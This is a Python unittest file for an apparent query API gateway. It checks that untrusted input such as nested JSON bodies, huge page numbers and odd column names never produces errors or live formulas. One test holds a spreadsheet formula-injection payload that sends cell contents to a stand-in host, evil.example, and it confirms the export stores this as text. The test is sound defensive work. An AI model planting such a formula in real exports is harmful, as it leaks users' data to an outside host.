"""What arrives from outside - request bodies, a database's own values and column names, Java sources - never a 500, a
formula or a lost value."""
import os
import sqlite3
import stat
import tempfile
import time
import unittest
import xml.etree.ElementTree as ET
from io import BytesIO
from unittest import mock

from openpyxl import load_workbook

from queryapigate import configcode, create_app, db, definitions, history, mcp_server
from queryapigate.formats import ResultSetDTO
from tests.helpers import create_key, put_connections, save_query, secret_of, write_connections
from tests.test_mcp import McpTestCase
from tests.test_spring_import import by_method, repository, run_import

ADMIN = {'X-API-Key': 'k'}


class FormatTests(unittest.TestCase):
    def test_a_repeated_name_never_takes_another_columns(self):
        for names, unique in ((['id', 'id'], ['id', 'id_2']),
                              (['id', 'id', 'id_2'], ['id', 'id_3', 'id_2']),
                              (['id', 'id_2', 'id', 'id'], ['id', 'id_2', 'id_3', 'id_4']),
                              (['id_2', 'id', 'id', 'id_2'], ['id_2', 'id', 'id_3', 'id_2_2'])):
            result = ResultSetDTO([tuple(range(len(names)))], names)
            self.assertEqual(result.columns, unique)
            self.assertEqual(sorted(result.as_dicts()[0].values()), list(range(len(names))))

    def test_a_spreadsheet_holds_text_never_a_formula(self):
        attack = '=HYPERLINK("https://evil.example/?"&A1,"open")'
        result = ResultSetDTO([(attack, '#N/A', '=', -1, 'plain')], ['=1+1', 'b', 'c', 'd', 'e'])
        sheet = load_workbook(BytesIO(result.to_xlsx().get_data())).active
        self.assertEqual([cell.value for cell in sheet[2]], [attack, '#N/A', '=', -1, 'plain'])
        self.assertEqual([cell.data_type for cell in sheet[2]], ['s', 's', 's', 'n', 's'])
        self.assertEqual(sheet['A1'].data_type, 's')

    def test_xml_is_well_formed_whatever_the_text(self):
        result = ResultSetDTO([('a\x00b\x0bc\ud800d￾e\tf\n\U0001f600',)], ['v'])
        self.assertEqual(ET.fromstring(result.to_xml().get_data())[0][0].text, 'abcde\tf\n\U0001f600')


class RequestTests(unittest.TestCase):
    def setUp(self):
        home = tempfile.TemporaryDirectory()
        self.addCleanup(home.cleanup)
        self.home = home.name
        patch = mock.patch.dict(os.environ, {'QUERYAPIGATE_HOME': home.name, 'QUERYAPIGATE_API_KEY': 'k'})
        patch.start()
        self.addCleanup(patch.stop)
        self.addCleanup(history.flush)
        path = os.path.join(home.name, 'data.sqlite')
        with sqlite3.connect(path) as conn:
            conn.execute('CREATE TABLE t (a INT)')
        conn.close()
        write_connections({'lite': {'db': 'sqlite', 'database': path, 'active': True}})
        self.client = create_app().test_client()

    def test_a_body_nested_without_end_is_a_bad_request(self):
        for depth in (150, 5000, 100_000):
            for opening, closing in (('[', ']'), ('{"a":', '}')):
                body = '{"sql": "SELECT 1", "connection_name": "lite", "params": ' + opening * depth + '1' + \
                    closing * depth + '}'
                for path in ('/execute_sql', '/api/v1/queries'):
                    answer = self.client.post(path, headers=ADMIN, data=body, content_type='application/json')
                    self.assertEqual((answer.status_code, answer.get_json()['code']), (400, 'invalid_body'),
                                     (depth, opening, path))

    def test_depth_is_counted_without_recursion(self):
        deep = []
        for _ in range(50_000):
            deep = [deep]
        self.assertTrue(definitions.deeper_than(deep, 100))
        self.assertFalse(definitions.deeper_than([[1], {'a': [2]}], 3))
        self.assertTrue(definitions.deeper_than([[[]]], 2))
        self.assertFalse(definitions.deeper_than([[[]]], 3))

    def test_a_configuration_file_nested_without_end(self):
        for text in ('[' * 20_000, '[' * 500 + ']' * 500):
            with self.assertRaises(configcode.ConfigInvalid):
                configcode.load(text)

    def test_a_page_no_database_can_count_to(self):
        for page in ('99999999999999999999999', '9' * 5000):
            answer = self.client.post(f'/execute_sql?page={page}', headers=ADMIN,
                                      json={'sql': 'SELECT a FROM t', 'connection_name': 'lite'})
            self.assertEqual((answer.status_code, answer.get_json()['code']), (400, 'invalid_paging'))
        answer = self.client.post('/execute_sql?page=1000000000000', headers=ADMIN,
                                  json={'sql': 'SELECT a FROM t', 'connection_name': 'lite'})
        self.assertEqual(answer.status_code, 200)

    @unittest.skipIf(os.name == 'nt', 'POSIX permissions')
    def test_the_store_and_its_backup_are_the_servers_alone(self):
        if db.is_postgres():
            self.skipTest('the store is a file only with SQLite')
        backup = os.path.join(self.home, 'backup.db')
        db.backup_sqlite(backup)
        for name in ('queryapigate.db', 'queryapigate.db-wal', 'backup.db'):
            path = os.path.join(self.home, name)
            if os.path.exists(path):
                self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o600, name)

    @unittest.skipIf(os.name == 'nt', 'POSIX permissions')
    def test_a_backup_over_a_file_keeps_that_files_permissions(self):
        if db.is_postgres():
            self.skipTest('the store is a file only with SQLite')
        backup = os.path.join(self.home, 'backup.db')
        open(backup, 'w').close()
        os.chmod(backup, 0o700)
        self.assertGreater(db.backup_sqlite(backup), 0)
        self.assertEqual(stat.S_IMODE(os.stat(backup).st_mode), 0o700)


class MongoOverMcpTests(McpTestCase):
    def test_a_find_with_its_exposure_off_isnt_run_by_name(self):
        put_connections(self.client, {'mg': {'db': 'mongo', 'host': 'h', 'username': 'u', 'database': 'd',
                                             'active': True}}, headers=self.admin_headers)
        for name, exposed in (('hidden', False), ('shown', True)):
            res = save_query(self.client, {'author': 'a', 'description': 'd', 'filename': name, 'connection_name': 'mg',
                                           'query_type': 'mongo', 'mongo_collection': 'c', 'mongo_filter': {},
                                           'mcp': exposed}, headers=self.admin_headers)
            self.assertEqual(res.status_code, 201, res.get_data(as_text=True))
        key = secret_of(create_key(self.client, self.admin_headers, name='agent', connections=['mg']))
        with mock.patch('queryapigate.engine.execute_mongo', return_value=ResultSetDTO([('x',)], ['a'])) as run:
            self.assertEqual(self.client.get('/q/hidden', headers={'X-API-Key': key}).status_code, 200)
            run.reset_mock()
            refused = mcp_server.handle_call(self.app, key, '', '127.0.0.1', 'hidden', {})
            self.assertEqual(refused['structuredContent']['code'], 'mcp_disabled')
            run.assert_not_called()
            self.assertFalse(mcp_server.handle_call(self.app, key, '', '127.0.0.1', 'shown', {}).get('isError'))


class SpringTests(unittest.TestCase):
    def test_constants_of_constants_dont_double_without_end(self):
        fields = ['String C0 = "0123456789";'] + [f'String C{i} = C{i - 1} + C{i - 1};' for i in range(1, 19)]
        sources = repository('\n'.join(fields) + '\n@Query(value = "SELECT " + C18, nativeQuery = true)\n'
                             'List<Object> big();\n@Query(value = "SELECT \'" + C3 + "\'", nativeQuery = true)\n'
                             'List<Object> small();')
        started = time.monotonic()
        result = run_import(sources=sources)
        self.assertLess(time.monotonic() - started, 5)
        found = {method: entry for (_, method), entry in by_method(result).items()}
        self.assertIn('longer than', str(found['big']))
        self.assertNotIn('longer than', str(found['small']))


if __name__ == '__main__':
    unittest.main()
